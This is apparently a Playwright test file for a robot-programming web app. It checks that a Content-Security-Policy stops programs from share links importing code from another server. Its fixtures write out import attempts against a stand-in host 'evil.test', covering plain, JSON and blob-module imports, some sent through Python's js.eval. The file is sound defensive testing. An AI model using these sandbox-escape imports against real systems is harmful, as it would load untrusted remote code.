/**
 * Issue #32: a program from a share link must not reach any other server.
 * The worker's deny-list removes fetch & co. by name, but `import("https://…")`
 * is syntax; the page's Content-Security-Policy (src/app/csp.ts), which the
 * program workers inherit because they start from blob: URLs
 * (src/control/sandbox.ts), is what blocks it.
 *
 * Three routes out are tried, in JavaScript and in Python (via js.eval):
 * a plain module import (script-src), a JSON module import (connect-src,
 * which the page needs open to https, so workers live in a frame with a
 * stricter policy), and a blob module that itself imports from another host.
 *
 * Every request to another host is answered from a route (so nothing touches
 * the network) and recorded: without the policies, the imports load the
 * routed answers and the test sees the requests.
 */
import { expect, test, type BrowserContext, type Page } from "@playwright/test";

const SHOTS = "test-results/screenshots";
const LOAD_MS = 60_000;
const EVIL = "https://evil.test";
/** What a program prints once all three attempts have settled and none got through. */
const ALL_BLOCKED = 'import: {"plain":"blocked","json":"blocked","blob":"blocked"}';

/** JavaScript that tries each way out and records how it went in `globalThis.r`. */
const ATTEMPTS = [
  'globalThis.r = { plain: "pending", json: "pending", blob: "pending" };',
  'const tryIt = (k, p) => p.then(() => { globalThis.r[k] = "loaded"; }, () => { globalThis.r[k] = "blocked"; });',
  `tryIt("plain", import("${EVIL}/beacon.js?t=" + Date.now()));`,
  `tryIt("json", import("${EVIL}/beacon.json", { with: { type: "json" } }));`,
  `tryIt("blob", import(URL.createObjectURL(new Blob(['import "${EVIL}/inner.js";'], { type: "text/javascript" }))));`,
].join("\n");

/** Records every request that leaves our origin, and answers it with a script that would say "loaded". */
async function watchOffOrigin(context: BrowserContext): Promise<string[]> {
  const leaks: string[] = [];
  await context.route(
    (url) => url.host !== "localhost:4173",
    (route) => {
      leaks.push(route.request().url());
      const json = route.request().url().includes(".json");
      return route.fulfill({
        status: 200,
        contentType: json ? "application/json" : "text/javascript",
        headers: { "Access-Control-Allow-Origin": "*" },
        body: json ? '{"id": 1}' : "export default 1;\n",
      });
    },
  );
  return leaks;
}

function collectErrors(page: Page): string[] {
  const errors: string[] = [];
  page.on("pageerror", (e) => errors.push(`pageerror: ${e.message}`));
  page.on("dialog", (d) => void d.accept());
  return errors;
}

/** A plain-format (`#s=0…`) share link for `recipe`. */
function plainLink(recipe: unknown): string {
  return "#s=0" + Buffer.from(JSON.stringify(recipe), "utf8").toString("base64url");
}

const program = (page: Page) => page.evaluate(() => window.__paiSim.program());
const output = (page: Page) => page.getByRole("complementary", { name: "Program your robot" }).getByLabel("Program output");

test("the page carries a Content-Security-Policy that only allows our own scripts", async ({ page }) => {
  await page.goto("./");
  const csp = await page.locator('meta[http-equiv="Content-Security-Policy"]').getAttribute("content");
  expect(csp).toMatch(/script-src 'self' blob:/);
  expect(csp).not.toMatch(/script-src[^;]*(https:|\*)/);
  // Before any script, so it covers all of them.
  const firstScriptAfterCsp = await page.evaluate(() => {
    const meta = document.querySelector('meta[http-equiv="Content-Security-Policy"]')!;
    const script = document.querySelector("script")!;
    return !!(meta.compareDocumentPosition(script) & Node.DOCUMENT_POSITION_FOLLOWING);
  });
  expect(firstScriptAfterCsp).toBe(true);
});

test.describe("phone", () => {
  test.use({ viewport: { width: 390, height: 844 }, hasTouch: true, isMobile: true });

  test("a JavaScript program from a link can't import code from another server", async ({ page, context }) => {
    const leaks = await watchOffOrigin(context);
    const errors = collectErrors(page);
    const code = [
      ATTEMPTS,
      'let said = "";',
      "function loop() {",
      "  robot.setWheels(0.6, 0.6);",
      "  const now = JSON.stringify(globalThis.r);",
      '  if (now !== said) { said = now; console.log("import: " + now); }',
      "}",
    ].join("\n");
    const recipe = {
      v: 2,
      robot: { version: 1, name: "Speedy", chassis: "chassis_large", wheels: "wheel_small", motor: "motor_strong", caster: "caster_ball", sensors: [], color: "#2f9e44" },
      env: "playground",
      program: { language: "javascript", code },
    };
    await page.goto(`./${plainLink(recipe)}`);
    await page.waitForFunction(() => window.__paiSim?.ready || window.__paiSim?.error, null, { timeout: 30_000 });
    expect(await page.evaluate(() => window.__paiSim.error)).toBeNull();

    await page.getByRole("region", { name: "Remix" }).getByRole("button", { name: "Run its program" }).tap();
    await expect.poll(() => program(page).then((p) => p.state)).toBe("running");
    // The import settles (rejected by the policy) while the robot keeps driving.
    await page.getByRole("button", { name: "Code", exact: true }).tap();
    await expect(output(page)).toContainText(ALL_BLOCKED, { timeout: 15_000 });
    await expect(output(page)).not.toContainText("loaded");
    const p = await program(page);
    expect(p.state).toBe("running");
    expect(p.wheels).toEqual({ left: 0.6, right: 0.6 });
    expect(leaks).toEqual([]);
    expect(errors).toEqual([]);
    await page.screenshot({ path: `${SHOTS}/sandbox-import-blocked-phone.png` });
  });

  test("a Python program can't import code from another server through js.eval", async ({ page, context }) => {
    test.setTimeout(150_000);
    const leaks = await watchOffOrigin(context);
    const errors = collectErrors(page);
    await page.goto("./?scene=sensors");
    await page.waitForFunction(() => window.__paiSim?.ready || window.__paiSim?.error, null, { timeout: 30_000 });
    const panel = page.getByRole("complementary", { name: "Program your robot" });
    await page.getByRole("button", { name: "Code", exact: true }).tap();
    await panel.getByLabel("Language").selectOption("Python");
    await panel.getByRole("textbox", { name: "Program" }).fill(
      [
        "import js",
        "from js import eval as e",
        `e(${JSON.stringify(ATTEMPTS)})`,
        'said = ""',
        "def loop():",
        "    global said",
        "    robot.set_wheels(0.3, 0.3)",
        "    now = js.JSON.stringify(js.r)",
        "    if now != said:",
        "        said = now",
        '        print("import: " + now)',
        "",
      ].join("\n"),
    );
    await panel.getByRole("button", { name: "Run" }).tap();
    await expect(output(page)).toContainText(ALL_BLOCKED, { timeout: LOAD_MS });
    await expect(output(page)).not.toContainText("loaded");
    expect((await program(page)).state).toBe("running");
    expect(leaks).toEqual([]);
    expect(errors).toEqual([]);
  });
});
